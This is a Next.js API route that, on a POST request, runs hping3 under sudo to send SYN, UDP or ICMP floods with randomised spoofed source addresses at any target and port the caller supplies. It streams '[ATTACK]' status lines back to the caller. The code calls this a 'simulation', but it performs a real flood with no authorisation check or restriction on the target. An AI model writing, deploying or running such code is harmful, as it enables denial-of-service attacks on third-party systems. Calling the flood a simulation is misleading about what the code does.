import { NextResponse } from 'next/server';
import { spawn } from 'child_process';

export async function POST(req: Request) {
  try {
    const { target, port, mode } = await req.json();

    if (!target) {
      return NextResponse.json({ error: 'Target is required' }, { status: 400 });
    }

    const encoder = new TextEncoder();
    
    const stream = new ReadableStream({
      async start(controller) {
        try {
          // hping3 -S --flood --rand-source -p <port> <target>
          // Note: This is an EXTREMELY high-volume tool.
          let args = ['-S', '--flood', '--rand-source', target];
          
          if (port) {
            args.push('-p', port);
          }

          if (mode === 'udp') {
            args = ['--udp', '--flood', '--rand-source', target];
          } else if (mode === 'icmp') {
            args = ['--icmp', '--flood', '--rand-source', target];
          }
          
          const proc = spawn('sudo', ['hping3', ...args]);
          
          controller.enqueue(encoder.encode(`[ATTACK] Initializing ${mode?.toUpperCase() || 'SYN'} Flood simulation...\n`));
          controller.enqueue(encoder.encode(`[ATTACK] Target: ${target}${port ? `:${port}` : ''}\n`));
          controller.enqueue(encoder.encode(`[ATTACK] Mode: Flood (+Random Source IP)\n\n`));

          proc.stdout.on('data', (data) => {
            controller.enqueue(encoder.encode(data.toString()));
          });

          proc.stderr.on('data', (data) => {
            controller.enqueue(encoder.encode(data.toString()));
          });

          proc.on('close', (code) => {
            controller.enqueue(encoder.encode(`\n[ATTACK] Simulation stopped (Code: ${code})\n`));
            controller.close();
          });
          
          proc.on('error', (err) => {
            controller.enqueue(encoder.encode(`\nError starting attack: ${err.message}. Is hping3 installed?\n`));
            controller.close();
          });

          return () => {
            if (proc) proc.kill('SIGTERM');
          };

        } catch (err: any) {
          controller.enqueue(encoder.encode(`Fatal Error: ${err.message}`));
          controller.close();
        }
      }
    });

    return new Response(stream, {
      headers: {
        'Content-Type': 'text/event-stream',
        'Cache-Control': 'no-cache',
        'Connection': 'keep-alive'
      }
    });

  } catch (err: any) {
    return NextResponse.json({ error: 'Internal Server Error', details: err.message }, { status: 500 });
  }
}
